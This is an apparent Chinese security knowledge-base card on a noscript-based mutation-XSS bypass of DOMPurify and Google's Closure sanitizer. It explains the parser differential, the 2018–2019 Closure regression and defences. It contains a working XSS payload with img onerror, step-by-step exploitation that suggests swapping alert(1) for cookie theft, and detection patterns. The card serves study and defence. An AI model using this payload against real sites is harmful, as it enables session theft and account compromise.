---
id: web-generic-xss-noscript-template-scripting-flag-mxss
title: noscript scripting 开关解析差异 mXSS：DOMPurify/Closure 用 template（禁用脚本）解析净化时 </noscript> 仅作 title 属性文本，启用脚本的 div.innerHTML 重解析提前闭合 noscript 复活 img onerror
type: scenario
domain: web
path: web/generic/xss
technique: noscript-scripting-flag-template-innerhtml-mxss
tags:
- web
- xss
- mxss
- mutation-xss
- dompurify
- closure-library
- noscript
- html-parser
- parser-differential
- sanitizer-bypass
cve: []
severity: high
confidence: high
affected_versions: Closure Library 2018-09-26 提交（删除额外过滤、改为返回 newTree.innerHTML）至 2019-02-22 回滚修复（原文标记）
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1332
  verified_at: '2026-12-16T20:53:28+08:00'
  notes: 已对照原文全文与 4 张图核对：payload <noscript><p title="</noscript><img src=x onerror=alert(1)>"> 禁用脚本/启用脚本两种解析结果与原文一致；图01 Google 搜索框载荷、图02 DOMPurify 1.0.10 演示器 Dirty/Clean HTML、图03 closure/goog/html/sanitizer/safedomtreeprocessor.js 从 XMLSerializer 序列化改为 return newTree.innerHTML 的提交 diff、图04 Chrome 弹窗 newtab says 1 与 Elements 中的 noscript/img 结构均核对一致；rawtext 示例 <div><script title="</div>"> 与 <script><div title="</script>"> 解析差异与原文一致。affected_versions 依原文明确时间线保留：2018-09-26 提交删除过滤，2019-02-22 回滚修复。dedup 除自身外 top 候选均为不同解析差异的 mXSS 卡（related），非同链，无重复。原文未展开 Google 线上页面净化结果进入启用脚本上下文的具体接线，卡内已注明；未实测复现。
url: /docs/web/generic/xss/web-generic-xss-noscript-template-scripting-flag-mxss/
draft: false
kb_aliases:
- noscript mXSS
- 突变XSS
- mutation XSS
- template.innerHTML 与 div.innerHTML 解析差异
- DOMPurify noscript 绕过
- Closure SafeDomTreeProcessor XSS
- </noscript> 提前闭合
---

## 一句话结论

DOMPurify/Closure `SafeDomTreeProcessor` 这类基于 `<template>` 的净化器把输入赋给 `template.innerHTML` 解析（此时 scripting 标志关闭，`<noscript>` 按普通元素解析），所以 `<noscript><p title="</noscript><img src=x onerror=alert(1)>">` 被当成 noscript 内一个 title 属性含特殊字符串的 p 元素、判定安全而不过滤；当这段 HTML 在启用 scripting 的上下文（如 `div.innerHTML`）重新解析时，`<noscript>` 走 rawtext 规则，文本中第一个 `</noscript>`（藏在 title 属性文本里）提前闭合 noscript，后面的 `<img src=x onerror=alert(1)>` 成为真实元素并执行事件处理器——noscript 依赖 scripting 标志的解析差异造成 mutation XSS（2019 年 Google 搜索经 Closure 库暴露的 XSS 即此机制）。

## 原理

- **mXSS 与 template 净化**：mXSS（突变 XSS）是浏览器对同一 HTML 字符串在不同上下文的解释不同造成的。DOMPurify 的工作方式是先把用户输入赋给 `template` 元素的 `innerHTML`，让浏览器解析但不执行（template 内容惰性），再清洗 DOM；Closure 的 `SafeDomTreeProcessor` 同样在 template 内处理 DOM 后输出字符串。HTML 规范本身提示，净化最可靠的办法是让浏览器先解释不执行，但“解析—重序列化—再解析”正是 mXSS 的入口。
- **noscript 的 scripting 标志差异**：HTML 规范规定 `<noscript>` 依浏览器 scripting 标志采用不同解析规则：
  - scripting 关闭（`template.innerHTML` 的解析上下文）：`<noscript>` 作为普通元素解析，内部标签正常建 DOM，引号内文本不会闭合元素。
  - scripting 开启（页面 `div.innerHTML`）：body 中的 `<noscript>` 按 rawtext 处理，分词器把内容都当文本，只看字面量 `</noscript>` 结束、不识别引号/属性。
- **载荷两次解析的对比**（原文 PoC：`<noscript><p title="</noscript><img src=x onerror=alert(1)>">`）：
  - 禁用脚本（净化器视角）解析为 `<noscript><p title="</noscript><img src=x onerror=alert(1)>"></p></noscript>`：`</noscript><img src=x onerror=alert(1)>` 整段是 p 的 `title` 属性值，页面没有可执行标签，净化器（DOMPurify/Closure）判定无风险、不过滤该内容。
  - 启用脚本（页面 `div.innerHTML` 视角）解析为 noscript 提前闭合后的结构：`<noscript><p title="</noscript>` 后紧跟真实标签 `<img src="x" onerror="alert(1)">`（原文写作 `<noscript><p title="</noscript>\n<img src="x" onerror="alert(1)">\n"">\n"`），img 解析失败即触发 `onerror` 执行 JS。
- **同类解析状态示例**（原文说明 rawtext 元素为何危险）：`<div><script title="</div>">` 中 `<script>` 进入脚本数据状态直到 `</script>`，`</div>` 只是脚本内容；而 `<script><div title="</script>">` 里 `</script>` 不被引号保护、直接闭合脚本。noscript 的差异就是把这种 rawtext 行为与“是否启用脚本”绑定了。
- **事件背景**：2018-09-26 Closure 库（Google 创建并用于 Google 搜索）的一次提交删除了部分输入过滤（图 03：`closure/goog/html/sanitizer/safedomtreeprocessor.js` 的 `processToString` 去掉 `new XMLSerializer().serializeToString(newTree)` 再截取首尾的序列化步骤，改为 `return newTree.innerHTML;`）；DOMPurify 也并非万能，少数情况需要额外过滤。2019-02 Masato Kinugawa 发现并报告，Google 于 2019-02-22 回滚该修改修复。因 Closure 也用于 Gmail、地图、文档等其他 Google 产品，同类风险面可能更广（原文判断）。

## 触发条件

- 目标用基于 `template`（scripting 关闭解析）的净化方式处理不可信 HTML（DOMPurify、Closure SafeDomTreeProcessor 等），且净化结果随后在启用 scripting 的上下文被当作 HTML 重新解析（`innerHTML`、二次拼接输出等）。
- 浏览器遵循 noscript 的 scripting 标志差异（原文演示为 Chrome）。
- 页面允许内联事件处理器执行（无禁用 `unsafe-inline` 的严格 CSP；示例用 `onerror`）。
- 原文未展开 Google 线上页面中净化结果如何进入启用脚本上下文的具体接线代码。

## 利用步骤

1. 找到“用户输入 → template 内解析净化 → 输出 HTML”的输入点（评论、搜索词、富文本等）。
2. 提交载荷 `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`。
3. 净化阶段（禁用 scripting）把它解析为 noscript > p[title=...]，无危险标签/属性，净化器放行。
4. 净化结果在启用 scripting 的页面上下文重新解析：noscript 在 title 属性文本里的 `</noscript>` 处提前闭合，`<img src=x onerror=alert(1)>` 成为真实元素，触发 onerror。
5. 将 `alert(1)` 换成实际 payload（窃取 Cookie、同源接口操作等）。

## PoC

```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

禁用脚本（sanitizer 的 template）解析结果：

```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>"></p></noscript>
```

启用脚本（页面 div.innerHTML）解析结果：

```html
<noscript><p title="</noscript>
<img src="x" onerror="alert(1)">
"">
```

原文附图：DOMPurify 1.0.10 演示器（图 02）Dirty HTML 为该载荷、Clean HTML 为 `<p title="</noscript><img src=x onerror=alert(1)>"></p>`；图 04 演示页在 Chrome 中弹出对话框（`newtab says 1`），显示 onerror 的 alert(1) 已执行。

## 变体与关联

- 其它 mXSS 解析差异（同目录）：`web-generic-xss-dompurify-mathml-mglyph-namespace-confusion-mxss`、`web-generic-xss-dompurify-svg-p-style-mutation-mxss`、`web-generic-xss-marked-sanitize-html-node-html-parser-mxss`、`web-generic-xss-justhtml-rawtext-style-serialization-mxss`、`web-generic-xss-vue-attribute-quote-svg-noscript-mxss`。
- 同机制的其它 rawtext/RCDATA 元素差异（script/style/textarea/title/xmp/iframe/noembed/noframes/plaintext）也可在“净化解析上下文”与“落地解析上下文”之间构造突变。
- 反向条件：如果净化器在启用 scripting 的上下文解析，或输出前用与浏览器一致的 HTML5 解析器在启用脚本条件下再清洗一次，该载荷会被识别为 noscript 外的 img onerror。

## 检测与防御

- 升级 DOMPurify/Closure 到修复版本（Google 对 Closure 的处理是回滚 2018-09-26 的改动，2019-02-22 修复）；跟踪安全公告。
- 避免“禁用脚本上下文净化 + 启用脚本上下文 innerHTML 输出”的组合；在最终输出前做一次与浏览器一致的解析/校验，或用严格的标签/属性不变式检查（noscript 内容同样按注入面处理）。
- 部署 CSP：禁止内联事件处理器（避免 `unsafe-inline`），用 nonce/hash 控制脚本。
- 检测：请求中出现 `<noscript>` 且其文本内含 `</noscript>`、`title="</noscript>`、`onerror=` 等组合特征；对净化器输出做 round-trip 幂等性测试（parse(sanitize(x)) 在启用脚本条件下仍无可执行节点）。
